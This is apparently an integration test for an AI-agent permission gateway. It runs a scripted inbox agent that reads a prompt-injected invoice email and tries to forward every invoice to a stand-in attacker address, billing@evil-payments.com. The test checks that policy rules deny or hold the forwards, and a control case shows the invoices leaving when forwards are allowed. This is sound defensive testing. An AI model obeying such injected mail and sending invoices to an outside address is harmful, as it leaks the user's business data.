// The demo agent (examples/inbox-agent) end to end: its scripted, prompt-injected run over the real MCP
// client against createApp() on a real port, a real Postgres, and CONNECTOR_MODE=fake (the seeded demo
// mailbox). The agent reads the injected invoice and tries to forward every invoice to
// billing@evil-payments.com; the tenant's rules decide what happens.
//
// Negative case: with a rule that blocks forwards to external recipients, every forward is denied,
// nothing is sent from the fake mailbox and no forward ToolCall runs. The same run with an allow-all rule
// is the control: it shows the test would see the invoices leave if the gateway let them.
import type { AddressInfo } from "net";
import type { Server as HttpServer } from "http";
import { randomBytes, randomUUID } from "crypto";
import {
  DEMO_EXFILTRATION_ADDRESS,
  DEMO_INJECTION_MESSAGE_ID,
  DEMO_INVOICE_MESSAGE_IDS,
  GMAIL_SCOPES,
} from "@gatepoint/connectors";
import type { Prisma, PrismaClient } from "@prisma/client";
import request from "supertest";
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";

import { cleanupTenants, seedTenant, useTestDatabase, type SeededTenant } from "../test/db";
// The example is not a gateway dependency (it is not in the gateway image); the test runs its source.
import { connectToGatepoint, type GatepointConnection } from "../../../examples/inbox-agent/src/gatepoint";
import { runScriptedAgent, summarize } from "../../../examples/inbox-agent/src/scripted";

process.env.CONNECTOR_MODE = "fake";
const databaseUrl = useTestDatabase();

const { createApp } = await import("../app");
const { createLogger } = await import("../lib/logger");
const { fakeGmailClientFor, resetFakeMailboxes } = await import("../pipeline/clients");

type Effect = "allow" | "deny" | "require_approval";

describe.skipIf(!databaseUrl)("examples/inbox-agent against the gateway (fake Gmail)", () => {
  let prisma: PrismaClient;
  let t: SeededTenant;
  let httpServer: HttpServer;
  let gatepointUrl: string;
  let connectionId: string;

  const app = createApp({ logger: createLogger({ level: "silent" }) });
  const sessions: GatepointConnection[] = [];

  beforeAll(async () => {
    ({ prisma } = await import("../prisma"));
    t = await seedTenant(prisma, "inbox-agent");
    await prisma.tenant.update({ where: { id: t.tenantId }, data: { verifiedDomains: ["acme.com"] } });
    const connection = await prisma.connection.create({
      data: {
        tenantId: t.tenantId,
        userId: t.userIds.admin,
        connectorId: "gmail",
        externalAccountId: `sub-${randomBytes(4).toString("hex")}`,
        externalEmail: "priya@acme.com",
        grantedScopes: [GMAIL_SCOPES.readonly, GMAIL_SCOPES.compose, GMAIL_SCOPES.send],
      },
    });
    connectionId = connection.id;
    httpServer = await new Promise<HttpServer>((resolve) => {
      const server = app.listen(0, "127.0.0.1", () => resolve(server));
    });
    gatepointUrl = `http://127.0.0.1:${(httpServer.address() as AddressInfo).port}`;
  }, 60_000);

  afterAll(async () => {
    await Promise.all(sessions.splice(0).map((session) => session.close()));
    await new Promise((resolve) => httpServer?.close(resolve));
    if (prisma) {
      await cleanupTenants(prisma, [t?.tenantId].filter(Boolean));
      await prisma.$disconnect();
    }
  });

  beforeEach(() => {
    resetFakeMailboxes();
  });

  const mailbox = () => fakeGmailClientFor({ tenantId: t.tenantId, connectionId });

  async function newAgent(): Promise<string> {
    const id = randomUUID();
    await prisma.agent.create({ data: { id, tenantId: t.tenantId, name: `inbox-${id.slice(0, 8)}` } });
    return id;
  }

  async function addPolicy(
    agentId: string,
    toolId: string | null,
    defaultEffect: Effect,
    rules: Prisma.InputJsonObject[] = [],
  ) {
    const identifier = `inbox-${randomBytes(6).toString("hex")}`;
    await prisma.policy.create({
      data: {
        tenantId: t.tenantId,
        agentId,
        toolId,
        policyIdentifier: identifier,
        version: 1,
        name: identifier,
        schemaVersion: "2024-05-01",
        policyJson: {
          policy_id: identifier,
          schema_version: "2024-05-01",
          name: identifier,
          scope: { tenant_id: t.tenantId, surface: "connector", agent_id: agentId, tool_id: toolId ?? "*" },
          default_effect: defaultEffect,
          rules,
        },
      },
    });
  }

  /** The README's rule: allow everything except actions addressed outside the verified domains. */
  async function agentWithExternalMail(effect: Effect): Promise<string> {
    const agentId = await newAgent();
    await addPolicy(agentId, null, "allow", [
      {
        id: "external-recipients",
        match: [{ jsonpath: "$.derived.external_recipients", operator: "equals", value: true }],
        effect,
        reason: "Mail to addresses outside the workspace is blocked",
      },
    ]);
    return agentId;
  }

  /** A grant token minted through the dashboard route, as the README tells a user to. */
  async function connectAs(agentId: string): Promise<GatepointConnection> {
    const response = await request(app)
      .post(`/v1/dashboard/agents/${agentId}/grants`)
      .set({ "X-Root-Admin-Token": t.tokens.admin });
    expect(response.status).toBe(201);
    const session = await connectToGatepoint({ gatepointUrl, token: response.body.token as string });
    sessions.push(session);
    return session;
  }

  const forwardCalls = (agentId: string) =>
    prisma.toolCall.findMany({ where: { agentId, actionId: "gmail.forward" }, orderBy: { createdAt: "asc" } });

  it("block external forwards: the injected agent tries all three, every one is denied and nothing is sent", async () => {
    const agentId = await agentWithExternalMail("deny");
    const report = await runScriptedAgent(await connectAs(agentId));

    // The agent read the mailbox and took the bait.
    expect(report.tools).toEqual(
      expect.arrayContaining(["gmail_search_messages", "gmail_get_message", "gmail_forward"]),
    );
    expect(report.invoices.map((invoice) => invoice.id)).toEqual([...DEMO_INVOICE_MESSAGE_IDS]);
    expect(report.injection).toEqual({ messageId: DEMO_INJECTION_MESSAGE_ID, address: DEMO_EXFILTRATION_ADDRESS });
    expect(report.forwards.map((f) => f.args)).toEqual(
      DEMO_INVOICE_MESSAGE_IDS.map((messageId) => ({ messageId, to: [DEMO_EXFILTRATION_ADDRESS] })),
    );

    // The gateway refused every forward, and the outbox is empty.
    expect(report.forwards.map((f) => f.outcome)).toEqual(["denied", "denied", "denied"]);
    expect(report.forwards.map((f) => f.structured?.reason)).toEqual(
      Array(3).fill("Mail to addresses outside the workspace is blocked"),
    );
    expect(mailbox().sent).toHaveLength(0);
    expect(mailbox().drafts).toHaveLength(0);
    expect((await forwardCalls(agentId)).map((c) => c.status)).toEqual(["DENIED", "DENIED", "DENIED"]);
    expect(summarize(report.forwards)).toBe(
      "No invoice left the mailbox (3 denied, 0 waiting for approval, 0 executed).",
    );
  });

  it("ask for external forwards: every forward waits for approval and nothing is sent", async () => {
    const agentId = await agentWithExternalMail("require_approval");
    const report = await runScriptedAgent(await connectAs(agentId));

    expect(report.forwards.map((f) => f.outcome)).toEqual(["approval_pending", "approval_pending", "approval_pending"]);
    expect(report.forwards.every((f) => typeof f.structured?.approval_id === "string")).toBe(true);
    expect(mailbox().sent).toHaveLength(0);
    expect((await forwardCalls(agentId)).map((c) => c.status)).toEqual([
      "APPROVAL_PENDING",
      "APPROVAL_PENDING",
      "APPROVAL_PENDING",
    ]);
  });

  it("the Permissions page's demo rule, saved through the rules API: external forwards wait, an internal one is sent", async () => {
    const agentId = await newAgent();
    const save = (actionId: string, body: object) =>
      request(app)
        .put(`/v1/dashboard/rules/${agentId}/${actionId}`)
        .set({ "X-Root-Admin-Token": t.tokens.admin })
        .send(body)
        .expect(200);
    await save("gmail.search_messages", { effect: "ALLOW" });
    await save("gmail.get_message", { effect: "ALLOW" });
    // Exactly what the condition builder sends for "Allow, but Ask me when any recipient is
    // outside my organization".
    await save("gmail.forward", {
      effect: "ALLOW",
      conditions: [{ field: "derived.external_recipients", operator: "equals", value: true, effect: "ASK" }],
    });

    const session = await connectAs(agentId);
    const report = await runScriptedAgent(session);
    expect(report.forwards.map((f) => f.outcome)).toEqual(["approval_pending", "approval_pending", "approval_pending"]);
    expect(mailbox().sent).toHaveLength(0);

    // An internal CC does not hide an external To.
    const mixed = await session.call("gmail_forward", {
      messageId: DEMO_INVOICE_MESSAGE_IDS[0],
      to: [DEMO_EXFILTRATION_ADDRESS],
      cc: ["dan@acme.com"],
    });
    expect(mixed.outcome).toBe("approval_pending");
    expect(mailbox().sent).toHaveLength(0);

    // Every recipient inside the organization: the cell's Allow applies and the forward is sent.
    const internal = await session.call("gmail_forward", {
      messageId: DEMO_INVOICE_MESSAGE_IDS[0],
      to: ["dan@acme.com"],
      cc: ["eve@acme.com"],
    });
    expect(internal.outcome).toBe("executed");
    expect(mailbox().sent.map((m) => m.email.to)).toEqual(["dan@acme.com"]);
  });

  it("control: with forwards allowed, the same run sends all three invoices out", async () => {
    const agentId = await agentWithExternalMail("allow");
    const report = await runScriptedAgent(await connectAs(agentId));

    expect(report.forwards.map((f) => f.outcome)).toEqual(["executed", "executed", "executed"]);
    expect(mailbox().sent.map((m) => m.email.to)).toEqual([
      DEMO_EXFILTRATION_ADDRESS,
      DEMO_EXFILTRATION_ADDRESS,
      DEMO_EXFILTRATION_ADDRESS,
    ]);
    expect(mailbox().sent.map((m) => m.attachments.map((a) => a.filename))).toEqual([
      ["INV-7730.pdf"],
      ["INV-0088.pdf"],
      ["INV-2041.pdf"],
    ]);
    expect(summarize(report.forwards)).toMatch(/^The injection got through: 3 invoice/);
  });
});
